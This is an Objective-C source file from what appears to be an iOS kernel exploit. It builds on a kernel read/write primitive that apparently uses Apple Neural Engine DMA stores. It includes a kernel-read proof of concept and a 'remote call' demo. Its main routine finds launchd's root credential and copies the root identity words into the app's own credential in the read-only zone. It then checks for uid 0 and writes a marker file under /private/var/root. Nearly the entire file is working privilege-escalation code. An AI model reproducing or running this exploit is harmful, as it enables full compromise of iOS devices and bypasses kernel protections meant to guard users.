#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#include <time.h>
#import <dispatch/dispatch.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (thread_ro credential swap to the existing kernel root ucred)

// iOS 27 places ucred and proc_ro/thread_ro in SPTM read-only zones. A DMA
// store from the ANE cannot modify those pages. Instead we keep a writable
// copy of this thread's thread_ro inside the pinned writable kernel scratch
// range, replace its credential pointers with the already-existing kernel
// root credential (vfs_context0.vc_ucred), and redirect this thread's t_ro
// pointer. The thread then runs with uid/gid 0 through the kernel's own
// credential object, with no RO-zone write and no forged credential layout.

static BOOL RootReadBytes(uint64_t address, void* output, size_t size) {
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static uint64_t RootElapsedMs(const struct timespec* start) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    return (uint64_t)(now.tv_sec - start->tv_sec) * 1000ULL + (uint64_t)(now.tv_nsec - start->tv_nsec) / 1000000ULL;
}

// Polls one cell after an ANE store, recording each distinct readback value
// with the elapsed ms since the poll started (first 8 distinct values only).
// Returns the last value observed.
static uint64_t RootPollCell(uint64_t cell, uint64_t stopValue, int polls, NSString** traceOut) {
    NSMutableString* trace = [NSMutableString string];
    struct timespec start;
    clock_gettime(CLOCK_MONOTONIC, &start);
    uint64_t last = ~UINT64_C(0), lastValue = 0;
    int shown = 0;
    for (int poll = 0; poll < polls; ++poll) {
        uint64_t seen = 0;
        if (RootReadBytes(cell, &seen, sizeof(seen)) && seen != last) {
            if (shown < 8) [trace appendFormat:@"%llums=%#llx ", RootElapsedMs(&start), seen];
            else if (shown == 8) [trace appendString:@"... "];
            ++shown;
            last = seen;
        }
        lastValue = seen;
        if (seen == stopValue) break;
        usleep(150 * 1000);
    }
    if (traceOut) *traceOut = trace;
    return lastValue;
}

static uint64_t RootU64(const uint8_t* bytes, size_t off) {
    uint64_t value = 0;
    memcpy(&value, bytes + off, sizeof(value));
    return value;
}

static uint32_t RootU32(const uint8_t* bytes, size_t off) {
    uint32_t value = 0;
    memcpy(&value, bytes + off, sizeof(value));
    return value;
}

static NSString* RootHex(const uint8_t* bytes, size_t length) {
    NSMutableString* text = [NSMutableString stringWithCapacity:length * 2];
    for (size_t i = 0; i < length; ++i) [text appendFormat:@"%02x", bytes[i]];
    return text;
}

// struct ucred (XNU 27):
//   +0x00 struct ucred_rw *cr_rw  (backref: cr_rw->crw_cred == cred)
//   +0x10 u_long cr_ref
//   +0x18 uid_t cr_uid, cr_ruid, cr_svuid
//   +0x24 u_short cr_ngroups, __cr_padding
//   +0x28 gid_t cr_groups[NGROUPS=16]
//   +0x68 gid_t cr_rgid, cr_svgid
//   +0x78 struct label *cr_label
static BOOL RootValidateCred(uint64_t address, uid_t expectedUid, BOOL requireBackref, uint64_t* rwOut) {
    uint8_t b[0x80];
    if (!RootReadBytes(address, b, sizeof(b))) return NO;
    uint64_t ref = RootU64(b, 0x10);
    if (ref == 0 || ref >= 0x00ffffffULL) return NO;
    if (RootU32(b, 0x18) != (uint32_t)expectedUid ||
        RootU32(b, 0x1c) != (uint32_t)expectedUid ||
        RootU32(b, 0x20) != (uint32_t)expectedUid) return NO;
    uint16_t ngroups = 0;
    memcpy(&ngroups, b + 0x24, sizeof(ngroups));
    if (ngroups > 16) return NO;
    uint64_t rw = RCDemoPointerForAccess(RootU64(b, 0x00));
    if (rw && !RCDemoKernelPointer(rw)) rw = 0;
    uint64_t backref = 0;
    BOOL hasBackref = rw && RootReadBytes(rw + 0x08, &backref, sizeof(backref)) && backref == address;
    if (requireBackref && !hasBackref) return NO;
    uint64_t label = RootU64(b, 0x78);
    if (label && !RCDemoKernelPointer(RCDemoPointerForAccess(label))) return NO;
    if (rwOut) *rwOut = rw;
    return YES;
}

static BOOL RootScanCredSlots(uint64_t base, size_t size, uid_t uid, BOOL requireBackref, uint64_t* credOut, uint32_t* slotOut, NSString** dump) {
    uint8_t* bytes = malloc(size);
    if (!bytes) return NO;
    BOOL found = NO;
    if (RootReadBytes(base, bytes, size)) {
        if (dump) *dump = RootHex(bytes, size > 0xc0 ? 0xc0 : size);
        for (size_t off = 0; off + 8 <= size && !found; off += 8) {
            uint64_t raw = RootU64(bytes, off);
            uint64_t candidate = RCDemoPointerForAccess(raw);
            if (!candidate || !RCDemoKernelPointer(candidate)) continue;
            if (!RootValidateCred(candidate, uid, requireBackref, NULL)) continue;
            if (credOut) *credOut = candidate;
            if (slotOut) *slotOut = (uint32_t)off;
            found = YES;
        }
    }
    free(bytes);
    return found;
}

// The kernel's pid 0 proc is not linked into the pid hash, so pid 0 cannot be
// resolved through RCDemoResolveProcByPID. Every user process rooted at uid 0
// (launchd first) keeps its own root ucred in proc_ro, so walk the low pids
// and return the first validated uid-0 credential. The first pass requires
// the ucred_rw backref; the second pass accepts an early-boot credential that
// has no backref (only reachable if no other root process is found).
static BOOL RootFindRootCred(uint64_t* credOut, pid_t* pidOut, uint32_t* slotOut, BOOL requireBackref) {
    for (pid_t pid = 1; pid <= 64; ++pid) {
        uint64_t proc = 0, procRO = 0, cred = 0;
        uint32_t slot = 0;
        if (!RCDemoResolveProcByPID(pid, &proc)) continue;
        if (!RCDemoReadPointer(proc + RCProcROOffset, &procRO) || !procRO) continue;
        if (!RootScanCredSlots(procRO, 0x100, 0, requireBackref, &cred, &slot, NULL)) continue;
        if (credOut) *credOut = cred;
        if (pidOut) *pidOut = pid;
        if (slotOut) *slotOut = slot;
        return YES;
    }
    return NO;
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      emit(@"start: ANE RO-zone cred probe");
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      KRWKernelLayout kernelLayout = {0};
      if (krw_resolved_layout(&kernelLayout) != KRWStatusOK) {
          emit(@"resolved layout unavailable");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t scratch = kernelLayout.scratchBase + info.kernelSlide;
      emit([NSString stringWithFormat:@"krw ready slide=%#llx scratch=%#llx size=%#llx", info.kernelSlide, scratch, kernelLayout.scratchSize]);
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          emit([NSString stringWithFormat:@"layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      const RCDemoLayout* layout = RCDemoCurrentLayout();
      emit([NSString stringWithFormat:@"layout ok vaBits=%u thread_t_tro=%#x", layout ? layout->kernel_va_bits : 0u, layout ? layout->thread_t_tro : 0u]);

      pid_t pid = getpid();
      uid_t uid = getuid();
      gid_t gid = getgid();
      uint64_t proc = 0, task = 0, mainThread = 0, mainThreadRO = 0;
      uint32_t ctid = 0;
      if (!RCDemoResolveProcByPID(pid, &proc) || !RCDemoResolveTaskForProc(proc, &task, &mainThread, &mainThreadRO, &ctid)) {
          emit(@"proc/task/thread resolution failed");
          krw_deinit();
          finish(NO);
          return;
      }
      // The worker thread that runs this block is not the process's first
      // thread. Resolve the calling thread's own kobject through
      // mach_thread_self() so the t_ro redirect lands on the thread that
      // actually performs getuid()/file syscalls below.
      mach_port_t selfPort = mach_thread_self();
      uint64_t thread = 0, threadRO = 0;
      if (!RCDemoResolvePortKobject(task, selfPort, &thread) || !thread || !RCDemoKernelPointer(thread)) {
          emit([NSString stringWithFormat:@"current thread kobject resolution failed (port=%#x)", selfPort]);
          krw_deinit();
          finish(NO);
          return;
      }
      uint32_t t_roFieldOff = layout ? layout->thread_t_tro : 0;
      if (!t_roFieldOff || !RootReadBytes(thread + t_roFieldOff, &threadRO, sizeof(threadRO)) || !threadRO || !RCDemoKernelPointer(threadRO)) {
          emit(@"current thread t_ro read failed");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t procRO = 0;
      RCDemoReadPointer(proc + RCProcROOffset, &procRO);
      emit([NSString stringWithFormat:@"pid=%d uid=%d gid=%d proc=%#llx procRO=%#llx mainThread=%#llx selfThread=%#llx threadRO=%#llx",
            pid, uid, gid, proc, procRO, mainThread, thread, threadRO]);

      NSString* troDump = nil;
      uint64_t ownCred = 0;
      uint32_t ownSlot = 0;
      if (!RootScanCredSlots(threadRO, 0x180, uid, YES, &ownCred, &ownSlot, &troDump)) {
          emit([NSString stringWithFormat:@"no ucred in threadRO; dump=%@", troDump ?: @"unreadable"]);
          krw_deinit();
          finish(NO);
          return;
      }
      emit([NSString stringWithFormat:@"own cred=%#llx slot=%#x rw=ok tro[0..0xbf]=%@", ownCred, ownSlot, troDump ?: @""]);

      uint64_t rootCred = 0;
      uint32_t rootSlot = 0;
      pid_t rootPid = 0;
      BOOL haveRoot = RootFindRootCred(&rootCred, &rootPid, &rootSlot, YES);
      if (haveRoot) {
          emit([NSString stringWithFormat:@"root cred=%#llx pid=%d slot=%#x backref=ok", rootCred, rootPid, rootSlot]);
      } else {
          haveRoot = RootFindRootCred(&rootCred, &rootPid, &rootSlot, NO);
          if (haveRoot) emit([NSString stringWithFormat:@"root cred=%#llx pid=%d slot=%#x backref=absent", rootCred, rootPid, rootSlot]);
      }
      if (!haveRoot) {
          emit(@"root ucred not found in any proc_ro (pid 1..64)");
          krw_deinit();
          finish(NO);
          return;
      }

      // === RO-zone write experiment v2 (post-18:08-panic, no thread_ro redirect) ===
      // v1 aborted in its writable-scratch self-test. Cause: the two-map ANE
      // plan (redirect geometry, pairCount 2) only exposes a store after the
      // measured 1.2 s visibility window, and v1 read the cell back right
      // away. The wrappers now wait for that window, including the flush of
      // the zero-redirect fake procedure before the first zero load.
      uint64_t w18 = 0, w20 = 0, w28 = 0, w68 = 0, w70 = 0;
      RootReadBytes(ownCred + 0x18, &w18, 8);
      RootReadBytes(ownCred + 0x20, &w20, 8);
      RootReadBytes(ownCred + 0x28, &w28, 8);
      RootReadBytes(ownCred + 0x68, &w68, 8);
      RootReadBytes(ownCred + 0x70, &w70, 8);
      uint64_t r18 = 0, r20 = 0, r28 = 0, r68 = 0, r70 = 0;
      RootReadBytes(rootCred + 0x18, &r18, 8);
      RootReadBytes(rootCred + 0x20, &r20, 8);
      RootReadBytes(rootCred + 0x28, &r28, 8);
      RootReadBytes(rootCred + 0x68, &r68, 8);
      RootReadBytes(rootCred + 0x70, &r70, 8);
      emit([NSString stringWithFormat:@"own 18=%#llx 20=%#llx 28=%#llx 68=%#llx 70=%#llx", w18, w20, w28, w68, w70]);
      emit([NSString stringWithFormat:@"root 18=%#llx 20=%#llx 28=%#llx 68=%#llx 70=%#llx", r18, r20, r28, r68, r70]);

      // Phase 1: characterise the ANE zero and max stores on reserved writable
      // scratch cells. Previous run: zero64 completed (status 0) and changed
      // exactly one word (cell 0x2840: marker -> 0x1c10), i.e. the store landed
      // but wrote a small run-dependent value instead of 0. This build runs:
      //   A1 zero64 on cell (marker)       -> trace 5 s
      //   A2 zero64 again on cell          -> same value or a new one?
      //   A3 zero64 on cell2 (marker)      -> does the value depend on address?
      //   B1 max64 on cell from 0          -> does max write the requested value?
      //   B2 max64 on cell2 from all-ones  -> true unsigned max (stays all-ones)?
      uint64_t cell = scratch + 0x2840ULL;
      uint64_t cell2 = scratch + 0x2860ULL;
      uint64_t saved1 = 0, saved2 = 0, seen = 0;
      RootReadBytes(cell, &saved1, 8);
      RootReadBytes(cell2, &saved2, 8);
      emit([NSString stringWithFormat:@"p1 cell=%#llx saved=%#llx cell2=%#llx saved2=%#llx", cell, saved1, cell2, saved2]);
      uint64_t marker = UINT64_C(0x1122334455667788);
      int w1 = krw_kwrite64(cell, marker);
      RootReadBytes(cell, &seen, 8);
      if (w1 != KRWStatusOK || seen != marker) {
          emit(@"p1 socket marker write failed");
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* trace = nil;
      int z1 = krw_kzero64_ane(cell);
      NSString* z1err = z1 == KRWStatusOK ? @"" : krw_last_error();
      uint64_t v1 = RootPollCell(cell, 0, 34, &trace);
      emit([NSString stringWithFormat:@"p1 A1 st=%d err=%@ trace=%@", z1, z1err, trace ?: @""]);

      int z2 = krw_kzero64_ane(cell);
      NSString* z2err = z2 == KRWStatusOK ? @"" : krw_last_error();
      uint64_t v2 = RootPollCell(cell, 0, 8, &trace);
      emit([NSString stringWithFormat:@"p1 A2 st=%d err=%@ trace=%@", z2, z2err, trace ?: @""]);

      int w2 = krw_kwrite64(cell2, marker);
      RootReadBytes(cell2, &seen, 8);
      int z3 = -1;
      NSString* z3err = @"";
      uint64_t v3 = 0;
      if (w2 == KRWStatusOK && seen == marker) {
          z3 = krw_kzero64_ane(cell2);
          z3err = z3 == KRWStatusOK ? @"" : krw_last_error();
          v3 = RootPollCell(cell2, 0, 8, &trace);
      }
      emit([NSString stringWithFormat:@"p1 A3 st=%d err=%@ trace=%@", z3, z3err, trace ?: @""]);

      uint64_t pattern = UINT64_C(0xdeadbeefcafebabe);
      int w3 = krw_kwrite64(cell, 0);
      RootReadBytes(cell, &seen, 8);
      int m1 = -1;
      NSString* m1err = @"";
      uint64_t vm = 0;
      if (w3 == KRWStatusOK && seen == 0) {
          m1 = krw_kmax64_ane(cell, pattern);
          m1err = m1 == KRWStatusOK ? @"" : krw_last_error();
          vm = RootPollCell(cell, pattern, 8, &trace);
      }
      emit([NSString stringWithFormat:@"p1 B1 st=%d err=%@ trace=%@", m1, m1err, trace ?: @""]);

      int w4 = krw_kwrite64(cell2, ~UINT64_C(0));
      RootReadBytes(cell2, &seen, 8);
      int m2 = -1;
      NSString* m2err = @"";
      uint64_t vm2 = 0;
      if (w4 == KRWStatusOK && seen == ~UINT64_C(0)) {
          m2 = krw_kmax64_ane(cell2, pattern);
          m2err = m2 == KRWStatusOK ? @"" : krw_last_error();
          vm2 = RootPollCell(cell2, pattern, 8, &trace);
      }
      emit([NSString stringWithFormat:@"p1 B2 st=%d err=%@ trace=%@", m2, m2err, trace ?: @""]);

      krw_kwrite64(cell, saved1);
      krw_kwrite64(cell2, saved2);
      emit([NSString stringWithFormat:@"p1 vals v1=%#llx v2=%#llx v3=%#llx vm=%#llx vm2=%#llx", v1, v2, v3, vm, vm2]);
      if (z1 != KRWStatusOK || v1 != 0) {
          emit(@"p1 ANE zero64 writes a non-zero value; aborting RO-zone attempt");
          krw_deinit();
          finish(NO);
          return;
      }
      emit(@"p1 ok");

      // Phase 2: clone the root credential's scalar identity words (uid/ruid/
      // svuid/groups/gid/flags — offsets 0x18..0x70) into our own ucred. These
      // pages are in the SPTM read-only kauth_cred zone; the ANE store path is
      // the only writer we can try without an EL1 permission fault.
      const uint32_t scalarOffsets[] = { 0x18, 0x20, 0x28, 0x30, 0x38, 0x40, 0x48, 0x50, 0x58, 0x60, 0x68, 0x70 };
      const uint64_t rootWords[] = { r18, r20, r28, 0, 0, 0, 0, 0, 0, 0, r68, r70 };
      size_t written = 0;
      for (size_t i = 0; i < sizeof(scalarOffsets) / sizeof(scalarOffsets[0]); ++i) {
          uint64_t word = rootWords[i];
          if (i >= 3 && i <= 9) {
              // groups[2..15]: keep root's own value from the live root cred.
              RootReadBytes(rootCred + scalarOffsets[i], &word, 8);
          }
          uint64_t target = ownCred + scalarOffsets[i];
          int writeStatus = (word == 0) ? krw_kzero64_ane(target) : krw_kwrite64_ane(target, word);
          NSString* writeErr = writeStatus == KRWStatusOK ? @"" : krw_last_error();
          uint64_t now = 0;
          RootReadBytes(target, &now, 8);
          if (writeStatus != KRWStatusOK || now != word) {
              emit([NSString stringWithFormat:@"p2 fail +%#x want=%#llx status=%d now=%#llx err=%@", scalarOffsets[i], word, writeStatus, now, writeErr]);
              emit(@"RO-zone write via ANE did not stick; ucred unchanged");
              krw_deinit();
              finish(NO);
              return;
          }
          written++;
      }
      emit([NSString stringWithFormat:@"p2 ok ucred words=%zu", written]);
      uid_t finalUid = getuid(), finalEuid = geteuid();
      gid_t finalGid = getgid(), finalEgid = getegid();
      emit([NSString stringWithFormat:@"after ane cred patch uid=%d euid=%d gid=%d egid=%d", finalUid, finalEuid, finalGid, finalEgid]);
      int rootAccess = access("/private/var/root", R_OK | X_OK);
      emit([NSString stringWithFormat:@"access(/private/var/root)=%d errno=%d", rootAccess, errno]);
      FILE* markerFile = fopen("/private/var/root/.terminus_root", "w");
      if (markerFile) {
          fprintf(markerFile, "Terminus ane cred root pid=%d\n", pid);
          fclose(markerFile);
          emit(@"root marker written: /private/var/root/.terminus_root");
      } else {
          emit([NSString stringWithFormat:@"root marker write failed errno=%d", errno]);
      }
      BOOL passed = (finalUid == 0 && finalEuid == 0);
      emit(passed ? @"ROOT OK: ucred zeroed through ANE" : @"ROOT FAILED: identity not elevated");
      krw_deinit();
      finish(passed);
    });
}
